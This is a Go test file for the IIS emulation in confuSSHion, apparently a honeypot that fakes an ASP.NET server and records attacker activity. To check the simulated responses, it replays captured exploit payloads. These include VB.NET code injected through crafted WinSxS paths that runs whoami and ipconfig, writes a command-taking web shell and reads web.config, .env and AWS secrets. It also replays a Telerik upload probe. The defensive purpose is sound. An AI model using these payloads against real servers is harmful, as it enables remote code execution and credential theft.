package iis

import (
	"bytes"
	"context"
	"io/fs"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestIISDefaultPagesAndHeaders(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})

	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	resp := app.Respond(req, nil, nil)
	if resp.Status != http.StatusOK {
		t.Fatalf("GET / status = %d, want 200", resp.Status)
	}
	if got := resp.Header.Get("Server"); got != ServerHeader {
		t.Errorf("Server = %q, want %q", got, ServerHeader)
	}
	if got := resp.Header.Get("X-Powered-By"); got != "ASP.NET" {
		t.Errorf("X-Powered-By = %q, want ASP.NET", got)
	}
	if !strings.Contains(string(resp.Body), "<title>IIS Windows</title>") {
		t.Errorf("body missing IIS title: %q", string(resp.Body))
	}

	req = httptest.NewRequest(http.MethodGet, "/default.aspx", http.NoBody)
	resp = app.Respond(req, nil, nil)
	if got := strings.Join(map[string][]string(resp.Header)["X-AspNet-Version"], ""); got != AspNetVersion {
		t.Errorf("X-AspNet-Version = %q, want %q", got, AspNetVersion)
	}

	req = httptest.NewRequest(http.MethodGet, "/web.config", http.NoBody)
	resp = app.Respond(req, nil, nil)
	if resp.Status != http.StatusNotFound || !strings.Contains(string(resp.Body), "404.8") {
		t.Errorf("GET /web.config => %d %q", resp.Status, string(resp.Body))
	}
	if ct := resp.Header.Get("Content-Type"); ct != "text/html" {
		t.Errorf("errorPage Content-Type = %q, want text/html (matching meta iso-8859-1)", ct)
	}

	// CONNECT proxy probes must be rejected with 405.0, never 200 OK welcome HTML.
	connReq := httptest.NewRequest(http.MethodConnect, "http://mapi.a1net.online:443", http.NoBody)
	connResp := app.Respond(connReq, nil, nil)
	if connResp.Status != http.StatusMethodNotAllowed || !strings.Contains(string(connResp.Body), "405.0") || connResp.Header.Get("Allow") == "" {
		t.Errorf("CONNECT => status=%d allow=%q body=%q", connResp.Status, connResp.Header.Get("Allow"), string(connResp.Body))
	}

	// OPTIONS, 403.14 directory browsing, ~1 shortname enumeration, and .axd stubs.
	opt := app.Respond(httptest.NewRequest(http.MethodOptions, "/", http.NoBody), nil, nil)
	if opt.Status != http.StatusOK || !strings.Contains(opt.Header.Get("Allow"), "OPTIONS") {
		t.Errorf("OPTIONS / => %d %v", opt.Status, opt.Header)
	}
	snHit := app.Respond(httptest.NewRequest(http.MethodGet, "/IISSTA~1*/a.aspx", http.NoBody), nil, nil)
	snMiss := app.Respond(httptest.NewRequest(http.MethodGet, "/ZZZZZZ~1*/a.aspx", http.NoBody), nil, nil)
	if snHit.Status != http.StatusNotFound || snMiss.Status != http.StatusBadRequest {
		t.Errorf("shortname enum => hit=%d miss=%d, want 404/400", snHit.Status, snMiss.Status)
	}
	axd := app.Respond(httptest.NewRequest(http.MethodGet, "/WebResource.axd?d=invalid", http.NoBody), nil, nil)
	if axd.Status != http.StatusInternalServerError || !strings.Contains(string(axd.Body), "invalid webresource request") {
		t.Errorf("WebResource.axd => %d %q", axd.Status, string(axd.Body))
	}
}

func TestIISSeedCreatesExpectedLayout(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	nodes := map[string]*vfs.Node{}
	app.Seed(nodes, time.Now().UTC())
	for _, want := range []string{
		"/C/inetpub/wwwroot/iisstart.htm",
		"/C/inetpub/wwwroot/web.config",
		"/C/Windows/System32/inetsrv/w3wp.exe",
		"/C/Windows/System32/inetsrv/config/applicationHost.config",
		"/C/Windows/Microsoft.NET/Framework64/v4.0.30319/vbc.exe",
		webapp.VFSPath(DefaultWinSxSWebAdmin + `\default.aspx`),
	} {
		if _, ok := nodes[want]; !ok {
			t.Errorf("Seed missing %s", want)
		}
	}
}

func TestIISNemesIISHeaderAndCommandSimulation(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})

	// 1. Header marker probe (no shell command).
	var recordedMethod, recordedEvidence string
	markerCode := strings.Join([]string{
		`#If P=0`,
		`End Sub`,
		`Shared Sub New`,
		`Dim r=HttpContext.Current.Response`,
		`r.Headers("X-Check")="ok-123"`,
		`r.Write("probe-body")`,
		`r.End`,
		`End Sub`,
		`#Const P=1`,
		`#EndIf`,
	}, "\u2028")
	target := "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+markerCode+"'/../../../../Windows/WinSxS/aspnet_webadmin/default.aspx")
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = target
	req = webapp.WithSubmissionRecorder(req, func(method, _, submitted string) {
		recordedMethod, recordedEvidence = method, submitted
	})

	resp := app.Respond(req, nil, func(method, _, _ string) (string, string) {
		recordedMethod = method
		return "", ""
	})
	if resp.Status != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.Status)
	}
	if got := resp.Header.Get("X-Check"); got != "ok-123" {
		t.Errorf("X-Check = %q, want ok-123", got)
	}
	if string(resp.Body) != "probe-body" {
		t.Errorf("body = %q, want probe-body", string(resp.Body))
	}
	if recordedMethod != nemesiisMethod || !strings.Contains(recordedEvidence, "X-Check=ok-123") {
		t.Errorf("recorded = (%q, %q)", recordedMethod, recordedEvidence)
	}

	// 2. Command execution with output written back to response.
	var ranCmd, ranUser string
	cmdCode := strings.Join([]string{
		`Shared Sub New`,
		`Dim p=New System.Diagnostics.ProcessStartInfo("cmd.exe","/c whoami")`,
		`Dim r=HttpContext.Current.Response`,
		`r.Write(p.StandardOutput.ReadToEnd())`,
		`End Sub`,
	}, "\u2028")
	req = httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+cmdCode+"'/.../Windows/WinSxS/default.aspx")
	resp = app.Respond(req, nil, func(_, user, cmd string) (string, string) {
		ranUser, ranCmd = user, cmd
		return `iis apppool\defaultapppool` + "\r\n", ""
	})
	if ranUser != DefaultUser || ranCmd != "whoami" {
		t.Errorf("ran = (%q, %q), want (%q, %q)", ranUser, ranCmd, DefaultUser, "whoami")
	}
	if !strings.Contains(string(resp.Body), `iis apppool\defaultapppool`) {
		t.Errorf("response body = %q, want whoami output", string(resp.Body))
	}
}

func TestIISDocRootFileAndFollowUpHandler(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	overlay := map[string][]byte{}

	writeCode := strings.Join([]string{
		`Shared Sub New`,
		`System.IO.File.WriteAllText(HttpContext.Current.Server.MapPath("~/diag.aspx"), "Request(""q"")")`,
		`End Sub`,
	}, "\u2028")
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RequestURI = "/(X(A))/:" + url.PathEscape("\u201d,1)\u2028"+writeCode+"'/.../Windows/WinSxS/default.aspx")
	req = webapp.WithFileWriter(req, func(_, p string, data []byte, _ fs.FileMode) error {
		overlay[p] = append([]byte(nil), data...)
		return nil
	})
	resp := app.Respond(req, nil, func(_, _, _ string) (string, string) { return "", "" })
	if resp.Status != http.StatusOK {
		t.Fatalf("write status = %d", resp.Status)
	}
	if _, ok := overlay["/C/inetpub/wwwroot/diag.aspx"]; !ok {
		t.Fatalf("expected /C/inetpub/wwwroot/diag.aspx in overlay, got %v", overlay)
	}

	var followCmd string
	req2 := httptest.NewRequest(http.MethodGet, "/diag.aspx?q=hostname", http.NoBody)
	req2 = webapp.WithFileReader(req2, func(_, p string) ([]byte, error) {
		return overlay[p], nil
	})
	resp2 := app.Respond(req2, nil, func(_, _, cmd string) (string, string) {
		followCmd = cmd
		return "WIN-TEST\r\n", ""
	})
	if followCmd != "hostname" || !strings.Contains(string(resp2.Body), "WIN-TEST") {
		t.Errorf("follow-up = (%q, %q)", followCmd, string(resp2.Body))
	}
}

func TestIISDirectories(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	files := map[string]string{"/C/inetpub/wwwroot/site/Default.htm": "<p>site</p>"}
	dirs := map[string]bool{"/C/inetpub/wwwroot/uploads": true, "/C/inetpub/wwwroot/site": true}
	get := func(target string) webapp.Response {
		req := webapp.WithFileReader(httptest.NewRequest(http.MethodGet, target, http.NoBody), func(_, p string) ([]byte, error) {
			if dirs[p] {
				return nil, vfs.ErrIsDir
			}
			if data, ok := files[p]; ok {
				return []byte(data), nil
			}
			return nil, vfs.ErrNotExist
		})
		return app.Respond(req, nil, nil)
	}
	for _, tt := range []struct {
		target string
		status int
		want   string
	}{
		{"/uploads/", http.StatusForbidden, "403.14"},
		{"/site/", http.StatusOK, "<p>site</p>"},
		{"/owa/", http.StatusNotFound, "404.0"},
		{"/.git/refs/", http.StatusNotFound, "404.0"},
		{"/Bin/ScreenConnect.ClientSetup.msi", http.StatusNotFound, "404.8"},
		{"/app_data/db.mdf", http.StatusNotFound, "404.8"},
	} {
		resp := get(tt.target)
		if resp.Status != tt.status || !strings.Contains(string(resp.Body), tt.want) {
			t.Errorf("GET %s => %d %q, want %d containing %q", tt.target, resp.Status, resp.Body, tt.status, tt.want)
		}
	}
}

func TestIISStaticMethods(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST"})
	for _, method := range []string{http.MethodPost, http.MethodPut, "ZDAY"} {
		resp := app.Respond(httptest.NewRequest(method, "/", http.NoBody), nil, nil)
		if resp.Status != http.StatusMethodNotAllowed || !strings.Contains(string(resp.Body), "405.0") ||
			resp.Header.Get("Allow") != "GET, HEAD, OPTIONS, TRACE" {
			t.Errorf("%s / => %d allow=%q", method, resp.Status, resp.Header.Get("Allow"))
		}
	}
	if resp := app.Respond(httptest.NewRequest(http.MethodPost, "/default.aspx", http.NoBody), nil, nil); resp.Status != http.StatusOK {
		t.Errorf("POST /default.aspx => %d, want 200 from ASP.NET", resp.Status)
	}
	if resp := app.Respond(httptest.NewRequest(http.MethodHead, "/", http.NoBody), nil, nil); resp.Status != http.StatusOK {
		t.Errorf("HEAD / => %d, want 200", resp.Status)
	}
}

func TestETag(t *testing.T) {
	// FILETIME 0x01c2b128ba2b4000, little-endian bytes in unpadded hex.
	if got, want := ETag(time.Date(2003, 1, 1, 0, 0, 0, 0, time.UTC), 0), `"0402bba28b1c21:0"`; got != want {
		t.Errorf("ETag = %s, want %s", got, want)
	}
	if got, want := ETag(time.Date(2003, 1, 1, 0, 0, 0, 0, time.UTC), 0x8d2), `"0402bba28b1c21:8d2"`; got != want {
		t.Errorf("ETag = %s, want %s", got, want)
	}
}

// stubPHP stands in for a PHP application in the web root.
type stubPHP struct{ got []string }

func (s *stubPHP) Respond(r *http.Request, _ []byte, _ webapp.Runner) webapp.Response {
	s.got = append(s.got, r.URL.Path)
	return webapp.Response{Status: http.StatusNotFound, Body: []byte("laravel")}
}

func (*stubPHP) Issue(_ *http.Request, data []byte) []byte {
	return []byte(strings.ReplaceAll(string(data), "SEED", "issued"))
}

// TestIISPHPSite checks the share of requests a PHP application in the web
// root gets: scripts and paths with no file, while IIS keeps its own pages,
// request filtering, and static files, which it serves through Issue.
func TestIISPHPSite(t *testing.T) {
	php := &stubPHP{}
	app := New(&Install{Started: time.Now().UTC(), Hostname: "WIN-TEST", PHP: php})
	get := func(target string) webapp.Response {
		req := webapp.WithFileReader(httptest.NewRequest(http.MethodGet, target, http.NoBody), func(_, p string) ([]byte, error) {
			switch p {
			case "/C/inetpub/wwwroot/.env":
				return []byte("DB_PASSWORD=SEED\n"), nil
			case "/C/inetpub/wwwroot/storage":
				return nil, vfs.ErrIsDir
			}
			return nil, vfs.ErrNotExist
		})
		return app.Respond(req, nil, nil)
	}
	if resp := get("/.env"); resp.Status != http.StatusOK || string(resp.Body) != "DB_PASSWORD=issued\n" {
		t.Errorf("GET /.env => %d %q", resp.Status, resp.Body)
	}
	if resp := get("/"); resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), "IIS") {
		t.Errorf("GET / => %d, want IIS's own start page", resp.Status)
	}
	if resp := get("/web.config"); resp.Status != http.StatusNotFound || !strings.Contains(string(resp.Body), "404.8") {
		t.Errorf("GET /web.config => %d, want request filtering's 404.8", resp.Status)
	}
	if resp := get("/storage/"); resp.Status != http.StatusForbidden {
		t.Errorf("GET /storage/ => %d, want 403.14", resp.Status)
	}
	for _, target := range []string{"/phpinfo.php", "/info.php", "/core/.env", "/missing.aspx"} {
		get(target)
	}
	if want := []string{"/phpinfo.php", "/info.php", "/core/.env", "/missing.aspx"}; strings.Join(php.got, " ") != strings.Join(want, " ") {
		t.Errorf("PHP got %q, want %q", php.got, want)
	}
}

// TestNemesIISLLMOnlyWhenUnresolved checks the payloads seen in the wild
// resolve without the LLM, MachineName included, and that one writing a
// value the evaluator cannot compute gets the LLM's VB.NET simulation.
func TestNemesIISLLMOnlyWhenUnresolved(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "app-srv01"})
	send := func(lines ...string) (webapp.Response, []*webapp.JSEvalRequest) {
		code := strings.Join(append(append([]string{`#If P=0`, `End Sub`, `Shared Sub New`}, lines...),
			`r.End`, `End Sub`, `Sub R(__ctrl)`, `#Const P=1`, `#EndIf`), " ")
		req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
		req.RequestURI = "/(X(A))/:" + url.PathEscape("”,1) "+code+"'/.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin/default.aspx")
		var calls []*webapp.JSEvalRequest
		req = webapp.WithJSSimulator(req, func(_ context.Context, sim *webapp.JSEvalRequest) webapp.JSEvalResult {
			calls = append(calls, sim)
			return webapp.JSEvalResult{Output: "Microsoft Windows NT 10.0.20348.0", OK: true}
		})
		return app.Respond(req, nil, func(_, _, _ string) (string, string) { return "iis apppool\\defaultapppool\r\n", "" }), calls
	}

	// The three shapes sprayed on 2026-12-10, with the curly quotes they use.
	resp, calls := send("Dim r=HttpContext.Current.Response", "r.Write(“NEMESIIS-R”)", "r.Write(“CE:”)",
		"r.Write(System.Environment.MachineName)", "r.Headers(“X-NemesIIS”)=“ab12cd34”", "r.Flush")
	var marker string
	for k, v := range resp.Header { // kept in the payload's own case
		if strings.EqualFold(k, "X-NemesIIS") {
			marker = strings.Join(v, "")
		}
	}
	if string(resp.Body) != "NEMESIIS-RCE:APP-SRV01" || marker != "ab12cd34" || len(calls) != 0 {
		t.Errorf("RCE probe => %q %v, %d LLM calls", resp.Body, resp.Header, len(calls))
	}
	resp, calls = send("Dim x=CreateObject(“WScript.Shell”).Exec(“whoami”)", "Dim r=HttpContext.Current.Response",
		"r.Write(x.StdOut.ReadAll)")
	if !strings.Contains(string(resp.Body), "defaultapppool") || len(calls) != 0 {
		t.Errorf("whoami probe => %q, %d LLM calls", resp.Body, len(calls))
	}
	_, calls = send("Dim r=HttpContext.Current.Response", "r.Headers(“X-Marker”)=“ab12cd34”")
	if len(calls) != 0 {
		t.Errorf("marker probe made %d LLM calls", len(calls))
	}

	resp, calls = send("Dim r=HttpContext.Current.Response", "Dim v=System.Environment.OSVersion.ToString()", "r.Write(v)")
	if len(calls) != 1 || calls[0].Language != webapp.LanguageVB || !strings.Contains(calls[0].Code, "OSVersion") ||
		string(resp.Body) != "Microsoft Windows NT 10.0.20348.0" {
		t.Errorf("OSVersion probe => %q, LLM calls %+v", resp.Body, calls)
	}
}

// TestTelerikRadAsyncUpload checks the handler answers the RAU probe as
// Telerik does, keeps an uploaded file as a sample, and is absent from a
// site that does not register it.
func TestTelerikRadAsyncUpload(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "app-srv01", Telerik: true})
	resp := app.Respond(httptest.NewRequest(http.MethodGet, "/Telerik.Web.UI.WebResource.axd?type=rau", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || string(resp.Body) != telerikRegistered {
		t.Errorf("GET ?type=rau => %d %q", resp.Status, resp.Body)
	}

	var form bytes.Buffer
	mw := multipart.NewWriter(&form)
	_ = mw.WriteField("rauPostData", "bG9yZW0=;aXBzdW0=")        //nolint:errcheck // bytes.Buffer
	fw, _ := mw.CreateFormFile("file", `C:\Users\x\payload.dll`) //nolint:errcheck // bytes.Buffer
	_, _ = fw.Write([]byte("MZ\x90\x00 not a real library"))     //nolint:errcheck // bytes.Buffer
	_ = mw.Close()                                               //nolint:errcheck // bytes.Buffer
	req := httptest.NewRequest(http.MethodPost, "/Telerik.Web.UI.WebResource.axd?type=rau", bytes.NewReader(form.Bytes()))
	req.Header.Set("Content-Type", mw.FormDataContentType())
	var kept []webapp.Artifact
	req = webapp.WithArtifactRecorder(req, func(a webapp.Artifact) { kept = append(kept, a) })
	resp = app.Respond(req, form.Bytes(), nil)
	if resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), `"FileName":"payload.dll"`) {
		t.Errorf("POST upload => %d %q", resp.Status, resp.Body)
	}
	if len(kept) != 1 || kept[0].Name != "telerik-rau-payload.dll" || !bytes.HasPrefix(kept[0].Data, []byte("MZ")) {
		t.Errorf("kept %+v", kept)
	}

	plain := New(&Install{Started: time.Now().UTC(), Hostname: "app-srv01"})
	if resp := plain.Respond(httptest.NewRequest(http.MethodGet, "/Telerik.Web.UI.WebResource.axd?type=rau", http.NoBody), nil, nil); resp.Status != http.StatusNotFound {
		t.Errorf("unregistered handler => %d", resp.Status)
	}
}

// TestNemesIISReconWithoutLLM replays the recon one-liners 185.177.72.45 sent
// on 2026-12-10, which went to the LLM 44 times. Each writes its finding to
// X-Marker, which the LLM cannot set, so all must be answered here.
func TestNemesIISReconWithoutLLM(t *testing.T) {
	app := New(&Install{Started: time.Now().UTC(), Hostname: "workstation-01"})
	files := map[string]string{"/C/inetpub/wwwroot/web.config": "<configuration>\r\n</configuration>\r\n"}
	send := func(expr string) (webapp.Response, []string, int) {
		code := strings.Join([]string{
			`#If P=0`, `End Sub`, `Shared Sub New`, `Dim r=HttpContext.Current.Response`,
			`r.Headers(“X-Marker”)=` + expr, `r.End`, `End Sub`, `Sub R(__ctrl)`, `#Const P=1`, `#EndIf`,
		}, "\u2028")
		req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
		req.RequestURI = "/(X(A))/:" + url.PathEscape("”,1)\u2028"+code+"'d2ca0e9f/.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin/default.aspx")
		llmCalls := 0
		req = webapp.WithJSSimulator(req, func(context.Context, *webapp.JSEvalRequest) webapp.JSEvalResult {
			llmCalls++
			return webapp.JSEvalResult{}
		})
		req = webapp.WithFileReader(req, func(_, p string) ([]byte, error) {
			if data, ok := files[p]; ok {
				return []byte(data), nil
			}
			return nil, fs.ErrNotExist
		})
		var ran []string
		resp := app.Respond(req, nil, func(_, _, cmd string) (string, string) {
			ran = append(ran, cmd)
			return "\r\nWindows IP Configuration\r\n", ""
		})
		return resp, ran, llmCalls
	}
	for _, tt := range []struct {
		expr, marker, ran string
		status            int
	}{
		{`CreateObject(“WScript.Shell”).Exec(“ipconfig ”&Chr(47)&“all”).StdOut.ReadAll().Trim()`, "Windows IP Configuration", "ipconfig /all", 200},
		{`CreateObject(“WScript.Shell”).Exec(“whoami ”&ChrW(&H2F)&“priv”).StdOut.ReadAll()`, "%0d%0aWindows IP Configuration%0d%0a", "whoami /priv", 200},
		{`HttpRuntime.AppDomainAppPath`, `C:\inetpub\wwwroot\`, "", 200},
		{`Join(System.IO.Directory.GetLogicalDrives(),Chr(124))`, `C:\`, "", 200},
		{`System.IO.File.ReadAllText(“C:”&Chr(47)&“inetpub”&Chr(47)&“wwwroot”&Chr(47)&“web.config”)`, "<configuration>%0d%0a</configuration>%0d%0a", "", 200},
		{`Environment.GetEnvironmentVariable(“COMPUTERNAME”)`, "WORKSTATION-01", "", 200},
		{`Environment.GetEnvironmentVariable(“AWS_SECRET_ACCESS_KEY”)`, "", "", 200},
		{`System.IO.File.ReadAllText(“C:”&Chr(47)&“inetpub”&Chr(47)&“wwwroot”&Chr(47)&“.env”)`, "", "", 500},
	} {
		resp, ran, llmCalls := send(tt.expr)
		marker, hasMarker := resp.Header["X-Marker"]
		if llmCalls != 0 || resp.Status != tt.status || strings.Join(marker, "") != tt.marker || hasMarker != (tt.marker != "") {
			t.Errorf("%s => %d X-Marker=%q (set %v), %d LLM calls; want %d %q", tt.expr, resp.Status, marker, hasMarker, llmCalls, tt.status, tt.marker)
		}
		if strings.Join(ran, ";") != tt.ran {
			t.Errorf("%s ran %q, want %q", tt.expr, ran, tt.ran)
		}
		if tt.status == 500 && !strings.Contains(string(resp.Body), "<title>Runtime Error</title>") {
			t.Errorf("%s body = %.80q, want ASP.NET's Runtime Error page", tt.expr, resp.Body)
		}
	}
}
